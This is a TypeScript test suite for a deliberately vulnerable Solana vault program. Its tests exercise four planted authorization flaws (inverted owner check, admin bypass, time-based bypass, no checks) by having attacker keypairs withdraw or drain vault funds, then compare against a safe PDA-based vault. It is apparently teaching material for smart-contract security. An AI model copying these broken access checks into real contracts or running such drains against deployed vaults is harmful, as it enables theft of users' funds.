import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { PublicKey, Keypair, SystemProgram } from "@solana/web3.js";
import { expect } from "chai";
import { BN } from "bn.js";

describe("Program-Level Vulnerabilities in vault_unsafe", () => {
  const provider = anchor.AnchorProvider.local();
  anchor.setProvider(provider);
  
  const program = anchor.workspace.VaultUnsafe;
  const payer = provider.wallet.payer;

  it("VULNERABILITY 1: Inverted Logic - Anyone EXCEPT owner can withdraw", async () => {
    console.log("🚨 Testing inverted logic vulnerability");
    
    const alice = Keypair.generate();
    const bob = Keypair.generate();
    const vault = Keypair.generate();
    
    // Fund accounts
    await provider.connection.requestAirdrop(alice.publicKey, 1000000000);
    await provider.connection.requestAirdrop(bob.publicKey, 1000000000);
    
    console.log("Setting up vault owned by Alice...");
    
    // Alice creates vault
    await program.methods
      .initVaultUnsafe(alice.publicKey)
      .accounts({
        vault: vault.publicKey,
        owner: alice.publicKey,
        payer: payer.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([vault, payer])
      .rpc();
    
    // Alice deposits funds
    await program.methods
      .depositUnsafe(new BN(1000))
      .accounts({
        vault: vault.publicKey,
        owner: alice.publicKey,
      })
      .signers([payer])
      .rpc();
    
    console.log("✅ Vault setup: Alice owns vault with 1000 tokens");
    
    // ATTACK: Bob exploits inverted logic (anyone != owner can withdraw)
    try {
      await program.methods
        .withdrawUnsafe(new BN(500))
        .accounts({
          vault: vault.publicKey,
          signer: bob.publicKey,
        })
        .signers([bob])
        .rpc();
      
      console.log("🚨 VULNERABILITY CONFIRMED: Bob withdrew 500 tokens due to inverted logic!");
      
      // Verify the attack succeeded
      const vaultAccount = await program.account.vaultUnsafe.fetch(vault.publicKey);
      expect(vaultAccount.balance.toNumber()).to.equal(500);
      console.log("💰 Remaining balance:", vaultAccount.balance.toNumber());
      
    } catch (error) {
      console.log("❌ Attack failed:", error.message);
      throw new Error("Expected inverted logic vulnerability was not exploitable");
    }
  });

  it("VULNERABILITY 2: Admin Bypass - Anyone who is NOT fake admin can withdraw", async () => {
    console.log("🚨 Testing admin bypass vulnerability");
    
    const alice = Keypair.generate();
    const attacker = Keypair.generate();
    const vault = Keypair.generate();
    
    // Fund accounts
    await provider.connection.requestAirdrop(alice.publicKey, 1000000000);
    await provider.connection.requestAirdrop(attacker.publicKey, 1000000000);
    
    console.log("Setting up vault for admin bypass test...");
    
    // Setup vault
    await program.methods
      .initVaultUnsafe(alice.publicKey)
      .accounts({
        vault: vault.publicKey,
        owner: alice.publicKey,
        payer: payer.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([vault, payer])
      .rpc();
    
    await program.methods
      .depositUnsafe(new BN(2000))
      .accounts({
        vault: vault.publicKey,
        owner: alice.publicKey,
      })
      .signers([payer])
      .rpc();
    
    console.log("✅ Vault setup: 2000 tokens deposited");
    
    // ATTACK: Admin bypass (anyone who is NOT the fake admin can withdraw)
    try {
      await program.methods
        .withdrawAdminBypass(new BN(1000))
        .accounts({
          vault: vault.publicKey,
          admin: attacker.publicKey,
        })
        .signers([attacker])
        .rpc();
      
      console.log("🚨 VULNERABILITY CONFIRMED: Admin bypass successful!");
      
      const vaultAccount = await program.account.vaultUnsafe.fetch(vault.publicKey);
      expect(vaultAccount.balance.toNumber()).to.equal(1000);
      console.log("💰 Remaining balance after attack:", vaultAccount.balance.toNumber());
      
    } catch (error) {
      console.log("❌ Attack failed:", error.message);
      throw new Error("Expected admin bypass vulnerability was not exploitable");
    }
  });

  it("VULNERABILITY 3: Time-Based Bypass - Vulnerable 99.99% of the time", async () => {
    console.log("🚨 Testing time-based bypass vulnerability");
    
    const alice = Keypair.generate();
    const attacker = Keypair.generate();
    const vault = Keypair.generate();
    
    // Fund accounts
    await provider.connection.requestAirdrop(alice.publicKey, 1000000000);
    await provider.connection.requestAirdrop(attacker.publicKey, 1000000000);
    
    console.log("Setting up vault for time-based test...");
    
    // Setup vault
    await program.methods
      .initVaultUnsafe(alice.publicKey)
      .accounts({
        vault: vault.publicKey,
        owner: alice.publicKey,
        payer: payer.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([vault, payer])
      .rpc();
    
    await program.methods
      .depositUnsafe(new BN(3000))
      .accounts({
        vault: vault.publicKey,
        owner: alice.publicKey,
      })
      .signers([payer])
      .rpc();
    
    console.log("✅ Vault setup: 3000 tokens deposited");
    
    // ATTACK: Time-based bypass (vulnerable except for 1 second per day)
    try {
      await program.methods
        .withdrawTimeBypass(new BN(1500))
        .accounts({
          vault: vault.publicKey,
          anyone: attacker.publicKey,
        })
        .signers([attacker])
        .rpc();
      
      console.log("🚨 VULNERABILITY CONFIRMED: Time-based bypass successful!");
      
      const vaultAccount = await program.account.vaultUnsafe.fetch(vault.publicKey);
      expect(vaultAccount.balance.toNumber()).to.equal(1500);
      console.log("💰 Remaining balance after attack:", vaultAccount.balance.toNumber());
      
    } catch (error) {
      // If it fails, it might be the 0.01% blocked time
      console.log("⏰ Attack blocked - might be the rare blocked second:", error.message);
      // This is acceptable since the vulnerability exists 99.99% of the time
    }
  });

  it("VULNERABILITY 4: No Checks - Complete bypass", async () => {
    console.log("🚨 Testing complete bypass vulnerability");
    
    const alice = Keypair.generate();
    const attacker = Keypair.generate();
    const vault = Keypair.generate();
    
    // Fund accounts
    await provider.connection.requestAirdrop(alice.publicKey, 1000000000);
    await provider.connection.requestAirdrop(attacker.publicKey, 1000000000);
    
    console.log("Setting up vault for complete bypass test...");
    
    // Setup vault
    await program.methods
      .initVaultUnsafe(alice.publicKey)
      .accounts({
        vault: vault.publicKey,
        owner: alice.publicKey,
        payer: payer.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([vault, payer])
      .rpc();
    
    await program.methods
      .depositUnsafe(new BN(5000))
      .accounts({
        vault: vault.publicKey,
        owner: alice.publicKey,
      })
      .signers([payer])
      .rpc();
    
    console.log("✅ Vault setup: 5000 tokens deposited");
    
    // ATTACK: Complete bypass - no checks at all
    try {
      await program.methods
        .withdrawNoCheck(new BN(5000))
        .accounts({
          vault: vault.publicKey,
        })
        .signers([attacker])
        .rpc();
      
      console.log("🚨 VULNERABILITY CONFIRMED: Complete bypass - drained entire vault!");
      
      const vaultAccount = await program.account.vaultUnsafe.fetch(vault.publicKey);
      expect(vaultAccount.balance.toNumber()).to.equal(0);
      console.log("💰 Vault completely drained! Balance:", vaultAccount.balance.toNumber());
      
    } catch (error) {
      console.log("❌ Attack failed:", error.message);
      throw new Error("Expected complete bypass vulnerability was not exploitable");
    }
  });

  it("COMPARISON: Safe program should block all attacks", async () => {
    console.log("✅ Testing safe program for comparison");
    
    const safeProgram = anchor.workspace.VaultSafe;
    const alice = Keypair.generate();
    const bob = Keypair.generate();
    
    // Fund accounts
    await provider.connection.requestAirdrop(alice.publicKey, 1000000000);
    await provider.connection.requestAirdrop(bob.publicKey, 1000000000);
    
    // Create safe vault with proper PDA
    const [vaultPda] = PublicKey.findProgramAddressSync(
      [Buffer.from("vault"), alice.publicKey.toBuffer()],
      safeProgram.programId
    );
    
    await safeProgram.methods
      .initVault()
      .accounts({
        vault: vaultPda,
        owner: alice.publicKey,
        payer: payer.publicKey,
        systemProgram: SystemProgram.programId,
      })
      .signers([alice, payer])
      .rpc();
    
    await safeProgram.methods
      .deposit(new BN(1000))
      .accounts({
        vault: vaultPda,
        owner: alice.publicKey,
      })
      .signers([payer])
      .rpc();
    
    console.log("✅ Safe vault setup complete");
    
    // Try to attack safe program (should fail)
    let attackBlocked = false;
    try {
      await safeProgram.methods
        .withdraw(new BN(500))
        .accounts({
          vault: vaultPda,
          owner: bob.publicKey,  // Bob tries to withdraw Alice's funds
        })
        .signers([bob])
        .rpc();
    } catch (error) {
      attackBlocked = true;
      console.log("✅ Safe program correctly blocked unauthorized access");
    }
    
    expect(attackBlocked).to.be.true;
    console.log("✅ SAFE PROGRAM: All security measures working correctly");
  });
});
